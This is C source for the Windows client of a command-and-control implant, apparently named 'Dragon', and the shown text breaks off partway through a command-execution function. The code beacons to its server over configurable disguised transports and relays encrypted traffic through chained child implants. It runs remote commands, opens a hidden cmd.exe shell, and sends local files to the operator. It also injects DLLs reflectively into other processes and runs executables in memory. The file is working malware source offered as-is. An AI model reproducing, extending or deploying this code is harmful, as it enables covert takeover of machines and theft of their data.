#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>
#include <winnt.h>
#include <minwinbase.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <iphlpapi.h>
#include <sodium.h>
#include <inttypes.h>

#include "crypto_dragon.h"
#include "client_config.h"
#include "transport.h"
#include "reflective_loader.h"
#include "reflective_loader_shellcode.h"
#include "malleable_profile.h"

#if defined(_MSC_VER) || defined(__BORLANDC__)
#pragma comment(lib,"Ws2_32.lib")
#endif


/* -- HTTP helpers (transport_http.c) ----------------------------------- */ 
void http_set_hs_mode    (transport_conn_t *conn, int enabled);
void http_set_shell_active(transport_conn_t *conn, int active);
void https_set_hs_mode(transport_conn_t *conn, int enabled);
void https_set_shell_active(transport_conn_t *conn, int active);

#define IS_HTTP (strcmp(UPSTREAM_TRANSPORT, "http") == 0)
#define IS_HTTPS (strcmp(UPSTREAM_TRANSPORT, "https") == 0)
#define IS_DNS (strcmp(UPSTREAM_TRANSPORT, "dns") == 0)

extern char g_dns_domain[256];
extern int  g_dns_poll_ms;

enum {
    OPCODE_LEN = 6,
    ID_LEN = 41
};

#define MAX 2048
#define FILE_CHUNK_SIZE 1900
#define LISTENER_TEXT_BUFSIZE 8192
#define ROUTES_TEXT_BUFSIZE   8192
#define PACKET_HEAD   (9 + ID_LEN)
#define MAX_PACKET_LEN (PACKET_HEAD + sizeof(((PACKET_DRAGON*)0)->payload))

CRITICAL_SECTION send_mutex;
CRITICAL_SECTION route_send_mutex; /* separate mutex for downstream/route sends
                                      to prevent deadlock in all-SMB chains */

char current_id[ID_LEN] = {0};
char father_id[ID_LEN] = {0};

static uint8_t key_tx[KEY_LEN];
static uint8_t iv_tx[NONCE_LEN];
static uint8_t ck_tx[KEY_LEN];
static dr_ctr_t tx_ctr = 0;
static uint64_t tx_epoch = 0;

static uint8_t key_rx[KEY_LEN];
static uint8_t iv_rx[NONCE_LEN];
static uint8_t ck_rx[KEY_LEN];
static uint64_t rx_epoch = 0;
static uint64_t last_rx_ctr = UINT64_MAX;

static uint8_t key_enc_father[KEY_LEN];
static uint8_t base_iv_father[NONCE_LEN];
static dr_ctr_t tx_ctr_father = 0;
static dr_ctr_t rx_ctr_father = 0;


//uploads variables
static FILE     *g_upload_fp    = NULL;
static char      g_upload_path[512] = {0};
static uint64_t  g_upload_bytes = 0;

static uint8_t  *g_pe_buf       = NULL;   /* buffer for PE               */
static uint64_t  g_pe_size      = 0;      /* size tot attended           */
static uint64_t  g_pe_received  = 0;      /* byte riceived until now     */
static char      g_pe_args[4096]= {0};    /* arguments (4KB, chunked)    */
static int       g_pe_args_done = 0;      /* 1 = args completed          */
static transport_conn_t *g_pe_conn  = NULL;
static transport_t      *g_pe_trans = NULL;

//download struct
typedef struct {
    char path[512];
    transport_conn_t *conn;
    transport_t *trans;
} DownloadCtx;

typedef struct {
    uint8_t          *pe_bytes;
    uint64_t          pe_size;
    char              args[4096];
    transport_conn_t *conn;
    transport_t      *trans;
} ExecMemCtx;

#include "dotnet_exec.h"
#include "coff_loader.h"

enum PacketOpcode {
    OPCODE_INIT = 0x00,
    OPCODE_BEACON = 0x01,
    OPCODE_EXEC_CMD = 0x02,
    OPCODE_SHELL_START = 0x03,
    OPCODE_DISCONNECT = 0x04,
    OPCODE_SHELL_DATA = 0x05,
    OPCODE_SHELL_END = 0x06,
    OPCODE_INJECT_DLL = 0x07,
    OPCODE_START_DLL_TRANSFER = 0x08,
    OPCODE_DLL_CHUNK = 0x09,
    OPCODE_END_DLL_TRANSFER = 0x0A,
    OPCODE_START_LISTENER = 0x0B,
    OPCODE_STOP_LISTENER = 0x0C,
    OPCODE_REG_NEW_CLIENT = 0x0D,
    OPCODE_REQ_LISTENERS  = 0x0E,
    OPCODE_REQ_ROUTES     = 0x0F,
    OPCODE_HANDSHAKE_PUBKEY = 0x10,
    OPCODE_HANDSHAKE_ACK = 0x11,
    OPCODE_CLIENT_ID_ASSIGN = 0x12,
    OPCODE_CLIENT_HANDSHAKE = 0x13,
    OPCODE_FILE_DOWNLOAD_REQ   = 0x14,
    OPCODE_FILE_DOWNLOAD_CHUNK = 0x15,
    OPCODE_FILE_DOWNLOAD_END   = 0x16,
    OPCODE_FILE_UPLOAD_START = 0x17,
    OPCODE_FILE_UPLOAD_CHUNK = 0x18, 
    OPCODE_FILE_UPLOAD_END = 0x19,
    OPCODE_EXEC_MEM_START = 0x1B,
    OPCODE_EXEC_MEM_CHUNK = 0x1C,
    OPCODE_EXEC_MEM_ARGS  = 0x1D,
    OPCODE_LISTENER_ACK = 0x1E
};

typedef struct RouteTable {
    char client_id[ID_LEN];
    transport_conn_t *conn;
    transport_t *trans;
    int port;
    uint8_t key_enc[KEY_LEN];
    uint8_t base_iv[NONCE_LEN];
    dr_ctr_t* tx_ctr;
    dr_ctr_t* rx_ctr;
    malleable_profile_t child_profile;
    int child_profile_received;
    struct RouteTable* next;
} RouteTable;

CRITICAL_SECTION ctr_mutex;

RouteTable* routing_table = NULL;
CRITICAL_SECTION routing_table_mutex;

typedef struct ListenerNode {
    char name[32];
    transport_t *trans;
    int listen_fd;
    int port;
    HANDLE thread;
    transport_conn_t *client_conn;
    HANDLE client_thread;
    malleable_profile_t profile;
    int profile_loaded;
    struct ListenerNode* next;
} ListenerNode;

ListenerNode* listener_list = NULL;
CRITICAL_SECTION listener_list_mutex;

transport_conn_t *upstream_conn;
transport_t *upstream_trans;

typedef struct {
    HANDLE hStdiWrite;
    HANDLE hStdoutRead;
    transport_conn_t *conn;
    transport_t *trans;
    HANDLE hProcess;
    HANDLE hThread;
    HANDLE hThreadHandle;
    volatile LONG active;
} SHELL_CTX;

static SHELL_CTX *g_shell = NULL;

typedef struct {
    char opCode[6];
    uint16_t payload_size;
    uint8_t target_level;
    char target_id[ID_LEN];
    char payload[1998];
} PACKET_DRAGON;

_Static_assert(sizeof(PACKET_DRAGON) == MAX, "PACKET_DRAGON size must be exactly 2048 bytes");

static BYTE *dll_buffer = NULL;
static size_t dll_offset = 0;
static DWORD target_pid = 0;
static int awaiting_dll = 0;

typedef struct PendingRoute {
    transport_conn_t *conn;
    transport_t *trans;
    uint8_t key_enc[KEY_LEN];
    uint8_t base_iv[NONCE_LEN];
    dr_ctr_t* tx_ctr;
    dr_ctr_t* rx_ctr;
    CRITICAL_SECTION mu;
    CONDITION_VARIABLE route_ready;
    BOOL route_assigned;
    char assigned_id[ID_LEN];
    malleable_profile_t child_profile;
    int child_profile_received;
    struct PendingRoute* next;
} PendingRoute;

PendingRoute* pending_list = NULL;
CRITICAL_SECTION pending_list_mutex;

void http_apply_profile(const char *user_agent, const char *content_type, const char *path_data, const char *path_hs, const char *extra_headers);
void https_apply_profile(const char *user_agent, const char *content_type, const char *path_data, const char *path_hs, const char *extra_headers);
void smb_apply_pipe_name(const char *name);
void http_server_set_listener_profile(int listen_fd, const malleable_profile_t *prof);
void https_server_set_listener_profile(int listen_fd, const malleable_profile_t *prof);
void http_set_padding(uint16_t pad_min, uint16_t pad_max);
void https_set_padding(uint16_t pad_min, uint16_t pad_max);
void tcp_set_padding(uint16_t pad_min, uint16_t pad_max);
void smb_set_padding(uint16_t pad_min, uint16_t pad_max);

static uint16_t g_beacon_interval_s = BEACON_INTERVAL;
static uint8_t  g_jitter_pct        = JITTER_PCT;
static uint16_t g_reconnect_delay_ms = RECONNECT_DELAY_MS;
static volatile int g_conn_alive     = 0;  /* 1 while connected, 0 on disconnect */

/* -------------------------------------------------------------------
 * build_local_profile - populates a malleable_profile_t from
 * compile-time.
 * ------------------------------------------------------------------- */
static void build_local_profile(malleable_profile_t *p)
{
    memset(p, 0, sizeof(*p));
    p->beacon_interval_s  = (uint16_t)BEACON_INTERVAL;
    p->jitter_pct         = (uint8_t)JITTER_PCT;
    p->reconnect_delay_ms = (uint16_t)RECONNECT_DELAY_MS;
    strncpy(p->http_user_agent,    HTTP_USER_AGENT_CFG,    MP_USER_AGENT_MAX - 1);
    strncpy(p->http_content_type,  HTTP_CONTENT_TYPE_CFG,  MP_CONTENT_TYPE_MAX - 1);
    strncpy(p->http_path_data,     HTTP_PATH_DATA_CFG,     MP_PATH_MAX - 1);
    strncpy(p->http_path_hs,       HTTP_PATH_HS_CFG,       MP_PATH_MAX - 1);
    strncpy(p->http_extra_headers, HTTP_EXTRA_HEADERS_CFG, MP_EXTRA_HEADERS_MAX - 1);
    strncpy(p->smb_pipe_name,      SMB_PIPE_NAME, MP_PIPE_NAME_MAX - 1);
}

/* =========================================================================
 * abort_pending
 *
 * Removes a PendingRoute from the pending list, closes the child
 * connection, and frees all associated resources (counters, mutex).
 * Used when the sub-client handshake fails or times out.
 * ====================================================================== */

static void abort_pending(PendingRoute *p, ListenerNode *node,
                           transport_conn_t *conn)
{
    EnterCriticalSection(&pending_list_mutex);
    PendingRoute **pp = &pending_list;
    while (*pp) {
        if (*pp == p) { *pp = p->next; break; }
        pp = &((*pp)->next);
    }
    LeaveCriticalSection(&pending_list_mutex);
    node->trans->close(conn);
    node->client_conn = NULL;
    DeleteCriticalSection(&p->mu);
    free(p->tx_ctr);
    free(p->rx_ctr);
    free(p);
}

/* =========================================================================
 * serialize_packet
 *
 * Writes a PACKET_DRAGON into a flat byte buffer suitable for
 * encryption and transmission. Layout: opcode(6) | size(2) |
 * level(1) | target_id(41) | payload(variable).
 * Returns total bytes written, or -1 on error.
 * ====================================================================== */

int serialize_packet(PACKET_DRAGON *p, char *buffer) {
    if (!p || !buffer) return -1;
    if (p->payload_size > sizeof p->payload) return -1;
    const size_t total_len = PACKET_HEAD + p->payload_size;
    if (total_len > MAX_PACKET_LEN) return -1;
    memcpy(buffer, p->opCode, OPCODE_LEN);
    uint16_t payload_size_net = htons(p->payload_size);
    memcpy(buffer + 6, &payload_size_net, sizeof(payload_size_net));
    buffer[8] = p->target_level;
    memcpy(buffer + 9, p->target_id, ID_LEN);
    memcpy(buffer + 9 + ID_LEN, p->payload, p->payload_size);
    return 9 + ID_LEN + p->payload_size;
}

/* =========================================================================
 * deserialize_packet
 *
 * Reads a flat byte buffer into a PACKET_DRAGON struct.
 * Inverse of serialize_packet. Returns 0 on success, -1 on error.
 * ====================================================================== */

int deserialize_packet(PACKET_DRAGON *p, char *buffer) {
    if (!p || !buffer) return -1;
    memcpy(p->opCode, buffer, OPCODE_LEN);
    p->opCode[OPCODE_LEN - 1] = '\0';  /* ensure NUL-terminated */
    uint16_t payload_size_net;
    memcpy(&payload_size_net, buffer + 6, sizeof(payload_size_net));
    p->payload_size = ntohs(payload_size_net);
    if (p->payload_size > sizeof(p->payload) - 1) {
        fprintf(stderr, "[WARN] payload_size %u exceeds buffer, truncating\n",
                p->payload_size);
        p->payload_size = (uint16_t)(sizeof(p->payload) - 1);
    }
    p->target_level = (uint8_t)buffer[8];
    memcpy(p->target_id, buffer + 9, ID_LEN);
    p->target_id[ID_LEN - 1] = '\0';
    memset(p->payload, 0, sizeof(p->payload));
    if (p->payload_size > 0)
        memcpy(p->payload, buffer + 9 + ID_LEN, p->payload_size);
    return 0;
}

/* =========================================================================
 * send_packet
 *
 * Encrypts and sends a single PACKET_DRAGON over the given transport.
 * Serializes the packet into plaintext, encrypts into a fixed-size
 * frame, and sends it atomically under send_mutex.
 * Returns 0 on success, -1 on failure.
 * ====================================================================== */

int send_packet(
        transport_conn_t *conn,
        transport_t *trans,
        PACKET_DRAGON *packet,
        uint8_t key[KEY_LEN],
        const uint8_t iv[NONCE_LEN],
        dr_ctr_t *tx_ctr,
        uint8_t ck[KEY_LEN],
        uint64_t *epoch)
{
    if (!conn || !trans || !packet) {
        fprintf(stderr, "[send_packet] NULL argument\n");
        return -1;
    }
    uint8_t plain[PLAINTEXT_SIZE] = {0};
    serialize_packet(packet, (char*)plain);

    uint8_t wire[WIRE_FRAME_SIZE];
    EnterCriticalSection(&send_mutex);
    if (dragon_encrypt_frame(key, iv, tx_ctr, plain, wire) != 0) {
        fprintf(stderr, "[CRYPTO] encrypt failed\n");
        LeaveCriticalSection(&send_mutex);
        return -1;
    }
    size_t sent = 0;
    while (sent < WIRE_FRAME_SIZE) {
        int n = trans->send(conn, (const char*)wire + sent, WIRE_FRAME_SIZE - sent);
        if (n <= 0) {
            LeaveCriticalSection(&send_mutex);
            return -1;
        }
        sent += (size_t)n;
    }

    /* rekey check */
    uint64_t cur = atomic_load(tx_ctr) - 1;
    uint64_t new_ep = cur / REKEY_INTERVAL;
    while (*epoch < new_ep) {
        dragon_rekey(key, ck);
        (*epoch)++;
    }
    LeaveCriticalSection(&send_mutex);
    return 0;
}

/* =========================================================================
 * send_packet_simple
 *
 * ====================================================================== */

int send_packet_simple(
        transport_conn_t *conn,
        transport_t *trans,
        PACKET_DRAGON *packet,
        const uint8_t key[KEY_LEN],
        const uint8_t iv[NONCE_LEN],
        dr_ctr_t *tx_ctr)
{
    if (!conn || !trans || !packet) {
        fprintf(stderr, "[send_packet_simple] NULL argument\n");
        return -1;
    }
    uint8_t plain[PLAINTEXT_SIZE] = {0};
    serialize_packet(packet, (char*)plain);

    uint8_t wire[WIRE_FRAME_SIZE];
    EnterCriticalSection(&send_mutex);
    if (dragon_encrypt_frame(key, iv, tx_ctr, plain, wire) != 0) {
        LeaveCriticalSection(&send_mutex);
        return -1;
    }
    size_t sent = 0;
    while (sent < WIRE_FRAME_SIZE) {
        int n = trans->send(conn, (const char*)wire + sent, WIRE_FRAME_SIZE - sent);
        if (n <= 0) {
            LeaveCriticalSection(&send_mutex);
            return -1;
        }
        sent += (size_t)n;
    }
    LeaveCriticalSection(&send_mutex);
    return 0;
}

/* -------------------------------------------------------------------
 * send_profile - builds PACKET_DRAGON with opcode 0x50.
 * ------------------------------------------------------------------- */
static int send_profile(transport_conn_t *conn, transport_t *trans,
                        uint8_t *key, uint8_t *iv,
                        dr_ctr_t *tx_ctr,
                        uint8_t *ck, uint64_t *epoch,
                        int use_simple)
{
    malleable_profile_t prof;
    build_local_profile(&prof);

    PACKET_DRAGON pkt;
    memset(&pkt, 0, sizeof(pkt));
    strncpy(pkt.opCode, OPCODE_PROFILE, sizeof(pkt.opCode) - 1);
    if (profile_serialize(&prof, (uint8_t *)pkt.payload, &pkt.payload_size) != 0) {
        printf("[ERROR] profile_serialize failed\n");
        return -1;
    }

    int ret;
    if (use_simple) {
        ret = send_packet_simple(conn, trans, &pkt, key, iv, tx_ctr);
    } else {
        ret = send_packet(conn, trans, &pkt, key, iv, tx_ctr, ck, epoch);
    }
    if (ret == 0)
        printf("[PROFILE] Sent profile (beacon=%us jitter=%u%%)\n",
               prof.beacon_interval_s, prof.jitter_pct);
    else
        printf("[ERROR] Failed to send profile\n");
    return ret;
}

/* =========================================================================
 * send_packet_route
 *
 * Encrypts and sends a packet through a routing table entry.
 * Uses the route's own crypto keys and counters. Loops to handle
 * partial sends. Returns 0 on success, -1 on failure.
 * ====================================================================== */

int send_packet_route(PACKET_DRAGON *packet, RouteTable *route) {
    if (!route || !route->conn || !route->trans) {
        fprintf(stderr, "[send_packet_route] NULL route/conn/trans\n");
        return -1;
    }
    uint8_t plain[PLAINTEXT_SIZE] = {0};
    serialize_packet(packet, (char *)plain);

    uint8_t wire[WIRE_FRAME_SIZE];
    EnterCriticalSection(&route_send_mutex);
    if (dragon_encrypt_frame(route->key_enc, route->base_iv,
                             route->tx_ctr, plain, wire) != 0) {
        fprintf(stderr, "[CRYPTO] encrypt failed (route)\n");
        LeaveCriticalSection(&route_send_mutex);
        return -1;
    }
    size_t sent = 0;
    while (sent < WIRE_FRAME_SIZE) {
        int n = route->trans->send(route->conn,
                (const char*)wire + sent, WIRE_FRAME_SIZE - sent);
        if (n <= 0) {
            LeaveCriticalSection(&route_send_mutex);
            return -1;
        }
        sent += (size_t)n;
    }
    LeaveCriticalSection(&route_send_mutex);
    return 0;
}

/* =========================================================================
 * two_layer_send
 *
 * Sends a packet with one or two encryption layers depending on
 * LEVEL_CLIENT. Level 1: single-layer encryption with server keys.
 * Level > 1: inner encryption (server end-to-end) + outer encryption
 * (father link). Shell data (0x05) uses a separate counter.
 * Returns 0 on success, negative on failure.
 * ====================================================================== */

int two_layer_send(transport_conn_t *conn, transport_t *trans,
                          const char *op, const void *buf, uint16_t len)
{
    if (!conn || !trans) {
        fprintf(stderr, "[two_layer_send] NULL conn/trans, dropping %s packet\n",
                op ? op : "?");
        return -1;
    }
    const size_t BLOB_OVERHEAD = TAG_LEN + CTR_HDR;
    if (len + BLOB_OVERHEAD > sizeof(((PACKET_DRAGON*)0)->payload))
        return -1;

    PACKET_DRAGON pkt = {0};
    snprintf(pkt.opCode, OPCODE_LEN, "%s", op);
    pkt.target_level = LEVEL_CLIENT;
    snprintf(pkt.target_id, ID_LEN, "%s", current_id);

    size_t copy_len = len > sizeof pkt.payload ? sizeof pkt.payload : len;
    if (buf && len > 0) memcpy(pkt.payload, buf, copy_len);

    if (LEVEL_CLIENT == 1) {
        pkt.payload_size = len;
        return send_packet(conn, trans, &pkt, key_tx, iv_tx,
                           &tx_ctr, ck_tx, &tx_epoch);
    }

    uint16_t blob_len;
    if (len == 0) {
        uint8_t dummy = 0;
        if (dragon_encryption_blob(key_tx, iv_tx, &tx_ctr,
                                   &dummy, 0,
                                   (uint8_t*)pkt.payload, &blob_len) != 0)
            return -2;
    } else {
        if (dragon_encryption_blob(key_tx, iv_tx, &tx_ctr,
                                   (uint8_t*)buf, len,
                                   (uint8_t*)pkt.payload, &blob_len) != 0)
            return -2;
    }
    pkt.payload_size = blob_len;

    return send_packet_simple(conn, trans, &pkt,
                              key_enc_father, base_iv_father, &tx_ctr_father);
}

/* =========================================================================
 * receive_packet
 *
 * Receives a full encrypted frame from the transport, decrypts it,
 * and deserializes into a PACKET_DRAGON. Blocks until a complete
 * frame arrives. Returns 0 on success, -1 on failure.
 * ====================================================================== */

int receive_packet(
        transport_conn_t *conn,
        transport_t *trans,
        PACKET_DRAGON *pkt,
        uint8_t key[KEY_LEN],
        const uint8_t iv[NONCE_LEN],
        uint8_t ck[KEY_LEN],
        uint64_t *epoch,
        uint64_t *last_ctr)
{
    uint8_t wire[WIRE_FRAME_SIZE];
    if (!recv_all(conn, trans, wire, WIRE_FRAME_SIZE)) return -1;

    uint64_t wire_ctr;
    memcpy(&wire_ctr, wire, CTR_HDR);

    if (*last_ctr != UINT64_MAX && wire_ctr <= *last_ctr) {
        fprintf(stderr, "[REPLAY] ctr %lu <= %lu\n",
                (unsigned long)wire_ctr, (unsigned long)*last_ctr);
        return -2;
    }

    
    EnterCriticalSection(&ctr_mutex);
    uint8_t plain[PLAINTEXT_SIZE];
    if (dragon_decrypt_frame(key, iv, wire, plain, NULL) != 0) {
        LeaveCriticalSection(&ctr_mutex);
        return -1;
    }
    uint64_t new_ep = wire_ctr / REKEY_INTERVAL;
    while (*epoch < new_ep) {
        dragon_rekey(key, ck);
        (*epoch)++;
    }
    LeaveCriticalSection(&ctr_mutex);

    *last_ctr = wire_ctr;
    return deserialize_packet(pkt, (char*)plain);
}

/* =========================================================================
 * receive_packet_simple
 *
 * Receives a full encrypted frame from the transport, decrypts it,
 * and deserializes into a PACKET_DRAGON. Blocks until a complete
 * frame arrives. Returns 0 on success, -1 on failure.
 * ====================================================================== */

int receive_packet_simple(
        transport_conn_t *conn,
        transport_t *trans,
        PACKET_DRAGON *pkt,
        const uint8_t key[KEY_LEN],
        const uint8_t iv[NONCE_LEN])
{
    uint8_t wire[WIRE_FRAME_SIZE];
    if (!recv_all(conn, trans, wire, WIRE_FRAME_SIZE)) return -1;

    uint8_t plain[PLAINTEXT_SIZE];
    if (dragon_decrypt_frame(key, iv, wire, plain, NULL) != 0) return -1;

    return deserialize_packet(pkt, (char*)plain);
}

/* =========================================================================
 * add_route_entry_full
 *
 * Allocates and prepends a new entry to the routing table linked list.
 * Stores the child's crypto keys and counter pointers for relay.
 * Caller must hold routing_table_mutex.
 * ====================================================================== */

void add_route_entry_full(const char *client_id, transport_conn_t *conn, transport_t *trans, int port,
    const uint8_t key_enc[KEY_LEN], const uint8_t base_iv[NONCE_LEN],
    dr_ctr_t* tx_ctr, dr_ctr_t* rx_ctr,
    const malleable_profile_t *profile, int profile_received)
{
    RouteTable *entry = malloc(sizeof(RouteTable));
    if (!entry) return;
    snprintf(entry->client_id, ID_LEN, "%s", client_id);
    entry->conn  = conn;
    entry->trans = trans;
    entry->port  = port;
    memcpy(entry->key_enc, key_enc, KEY_LEN);
    memcpy(entry->base_iv, base_iv, NONCE_LEN);
    entry->tx_ctr = tx_ctr;
    entry->rx_ctr = rx_ctr;
    if (profile && profile_received) {
        memcpy(&entry->child_profile, profile, sizeof(malleable_profile_t));
        entry->child_profile_received = 1;
    } else {
        entry->child_profile_received = 0;
    }
    entry->next   = routing_table;
    routing_table = entry;
}

/* =========================================================================
 * get_routes_text
 *
 * Builds a human-readable string listing all routing table entries.
 * Caller must free the returned buffer. Thread-safe.
 * ====================================================================== */

static char *get_routes_text(void) {
    char *buf = malloc(ROUTES_TEXT_BUFSIZE), *p = buf;
    size_t cap = ROUTES_TEXT_BUFSIZE, used = 0;
    EnterCriticalSection(&routing_table_mutex);
    RouteTable *r = routing_table;
    if (!r) used += snprintf(p, cap - used, "(empty routing table)\n");
    while (r && used < cap - 128) {
        used += snprintf(p + used, cap - used, "ID: %s  |  Port: %d\n",
                         r->client_id, r->port);
        r = r->next;
    }
    LeaveCriticalSection(&routing_table_mutex);
    buf[used] = '\0';
    return buf;
}

/* =========================================================================
 * send_shell_data [LEGACY]
 *
 * Sends shell output data in chunks that fit within a single packet
 * payload. Uses two_layer_send with opcode 0x05. Reserved for future
 * use as an alternative to inline shell sending.
 * ====================================================================== */

static void send_shell_data(transport_conn_t *conn, transport_t *trans,
                             const char *buf, size_t len)
{
    const size_t TAG_BYTES = crypto_aead_chacha20poly1305_ietf_ABYTES;
    const size_t MAX_CLEAR = sizeof(((PACKET_DRAGON*)0)->payload) - TAG_BYTES - CTR_HDR;
    while (len) {
        size_t chunk = (len > MAX_CLEAR) ? MAX_CLEAR : len;
        if (two_layer_send(conn, trans, "0x05", buf, (uint16_t)chunk) != 0) {
            printf("[ERROR] send_shell_data failed\n");
            return;
        }
        buf += chunk;
        len -= chunk;
    }
}

/* =========================================================================
 * shell_reader [LEGACY]
 *
 * Background thread that reads stdout from the interactive shell
 * process and forwards each chunk to the server via two_layer_send.
 * Exits when the shell closes or a send fails.
 * ====================================================================== */

static DWORD WINAPI shell_reader(LPVOID arg)
{
    char  buf[1024];
    DWORD rd;
    while (g_shell && g_shell->active) {
        if (!ReadFile(g_shell->hStdoutRead, buf, sizeof(buf), &rd, NULL) || rd == 0)
            break;
        if (two_layer_send(g_shell->conn, g_shell->trans, "0x05", buf, (uint16_t)rd) != 0) {
            printf("[ERROR] shell_reader: send failed\n");
            break;
        }
    }
    return 0;
}

/* =========================================================================
 * start_interactive_shell [LEGACY]
 *
 * Spawns cmd.exe with redirected stdin/stdout pipes and starts the
 * shell_reader thread to forward output. Only one shell can be
 * active at a time (guarded by g_shell).
 * ====================================================================== */

static void start_interactive_shell(transport_conn_t *conn, transport_t *trans) {
    printf("[SHELL] start_interactive_shell() called\n");
    if (g_shell) return;

    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE inR = NULL, inW = NULL, outR = NULL, outW = NULL;
    if (!CreatePipe(&outR, &outW, &sa, 0)) {
        fprintf(stderr, "CreatePipe stdout FAILED %lu\n", GetLastError());
        return;
    }
    if (!CreatePipe(&inR, &inW, &sa, 0)) {
        fprintf(stderr, "CreatePipe stdin FAILED %lu\n", GetLastError());
        CloseHandle(outR); CloseHandle(outW);
        return;
    }
    SetHandleInformation(outR, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(inW,  HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si = {0};
    si.cb        = sizeof(si);
    si.dwFlags   = STARTF_USESTDHANDLES;
    si.hStdInput  = inR;
    si.hStdOutput = outW;
    si.hStdError  = outW;

    PROCESS_INFORMATION pi = {0};
    char cmdLine[] = "cmd.exe /Q /D /K";
    if (!CreateProcessA(NULL, cmdLine, NULL, NULL, TRUE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(inR); CloseHandle(inW);
        CloseHandle(outR); CloseHandle(outW);
        return;
    }

    CloseHandle(inR);
    CloseHandle(outW);

    g_shell = (SHELL_CTX *)calloc(1, sizeof(SHELL_CTX));
    g_shell->hStdiWrite   = inW;
    g_shell->hStdoutRead  = outR;
    g_shell->conn         = conn;
    g_shell->trans        = trans;
    g_shell->hProcess     = pi.hProcess;
    g_shell->hThreadHandle= pi.hThread;
    g_shell->active       = 1;

    g_shell->hThread = CreateThread(NULL, 0, shell_reader, NULL, 0, NULL);
    if (!g_shell->hThread) {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        CloseHandle(inW);
        CloseHandle(outR);
        free(g_shell);
        g_shell = NULL;
    }
}

/* =========================================================================
 * download_thread
 *
 * Reads a local file and sends it to the server in chunks (opcode
 * 0x15). Each chunk carries a 4-byte index followed by up to
 * FILE_CHUNK_SIZE bytes of data. Sends 0x16 with total bytes when
 * done. Runs in a detached thread, frees its DownloadCtx on exit.
 * ====================================================================== */

DWORD WINAPI download_thread(LPVOID arg) {
    DownloadCtx *ctx = (DownloadCtx*)arg;

    FILE *fp = fopen(ctx->path, "rb");
    if (!fp) {
        printf("[DOWNLOAD] Error not be possible open %s\n", ctx->path);
        uint64_t zero = 0;
        two_layer_send(ctx->conn, ctx->trans, "0x16", &zero, sizeof zero);
        free(ctx);
        return 0;
    }

    uint8_t  buf[FILE_CHUNK_SIZE];
    uint32_t chunk_idx  = 0;
    uint64_t total_sent = 0;
    size_t   n;

    while((n = fread(buf, 1, sizeof buf, fp)) > 0) {
        uint8_t payload[4 + FILE_CHUNK_SIZE];
        uint32_t idx_le = chunk_idx;
        memcpy(payload, &idx_le, 4);
        memcpy(payload + 4, buf, n);

        if (two_layer_send(ctx->conn, ctx->trans, "0x15", payload, (uint16_t)(4 + n)) != 0) {
            printf("[DOWNLOAD] Error chunk %u\n", chunk_idx);
            break;
        }
        chunk_idx++;
        total_sent += n;
    }
    fclose(fp);
    uint64_t total_le = total_sent;
    two_layer_send(ctx->conn, ctx->trans, "0x16", &total_le, sizeof(total_le));

    printf("[DOWNLOAD] Completed: %s (%llu byte)\n", ctx->path, (unsigned long long)total_sent);
    free(ctx);
    return 0;
}

/* =========================================================================
 * find_reflective_loader_offset
 *
 * Parses the export table of a raw DLL buffer to find the RVA of
 * the "ReflectiveLoader" export. Returns 0 if not found.
 * ====================================================================== */

DWORD find_reflective_loader_offset(BYTE *dll_buf) {
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)dll_buf;
    IMAGE_NT_HEADERS *nt  = (IMAGE_NT_HEADERS *)(dll_buf + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY *export_dir =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    IMAGE_EXPORT_DIRECTORY *exports =
        (IMAGE_EXPORT_DIRECTORY *)(dll_buf + export_dir->VirtualAddress);
    DWORD *names     = (DWORD *)(dll_buf + exports->AddressOfNames);
    WORD  *ordinals  = (WORD  *)(dll_buf + exports->AddressOfNameOrdinals);
    DWORD *functions = (DWORD *)(dll_buf + exports->AddressOfFunctions);
    for (DWORD i = 0; i < exports->NumberOfNames; i++) {
        char *func_name = (char *)(dll_buf + names[i]);
        if (strcmp(func_name, "ReflectiveLoader") == 0) {
            WORD  ordinal  = ordinals[i];
            DWORD func_rva = functions[ordinal];
            return func_rva;
        }
    }
    return 0;
}

/* =========================================================================
 * inject_dll_reflective_in_target [LEGACY]
 *
 * Performs reflective DLL injection into a remote process. Allocates
 * RWX memory, writes the DLL, resolves the ReflectiveLoader offset,
 * and launches it via CreateRemoteThread. Legacy code path.
 * ====================================================================== */

void inject_dll_reflective_in_target(BYTE *dll_buf, size_t dll_size, DWORD pid) {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) return;
    LPVOID remoteBuf = VirtualAllocEx(hProcess, NULL, dll_size,
                                      MEM_COMMIT | MEM_RESERVE,
                                      PAGE_EXECUTE_READWRITE);
    if (!remoteBuf) { CloseHandle(hProcess); return; }
    SIZE_T written;
    if (!WriteProcessMemory(hProcess, remoteBuf, dll_buf, dll_size, &written)
        || written != dll_size) {
        VirtualFreeEx(hProcess, remoteBuf, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return;
    }
    DWORD offset = find_reflective_loader_offset(dll_buf);
    LPTHREAD_START_ROUTINE loader =
        (LPTHREAD_START_ROUTINE)((ULONG_PTR)remoteBuf + offset);
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
                                        loader, remoteBuf, 0, NULL);
    if (hThread) CloseHandle(hThread);
    CloseHandle(hProcess);
}

/* =========================================================================
 * execute_command
 *
 * Runs a single command via "cmd.exe /c" with redirected output.
 * Reads stdout/stderr and sends it back to the server in chunks
 * using two_layer_send (opcode 0x02). Blocks until the command
 * completes.
 * ====================================================================== */

void execute_command(const char *cmd, transport_conn_t *conn, transport_t *trans) {
    printf("0x02 received %s\n", cmd);
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE hRead, hWrite;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return;

    STARTUPINFO si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb        = sizeof(si);
    si.dwFlags   = STARTF_USESTDHANDLES;
    si.hStdOutput = hWrite;
    si.hStdError  = hWrite;

    size_t needed = strlen(cmd) + 16;
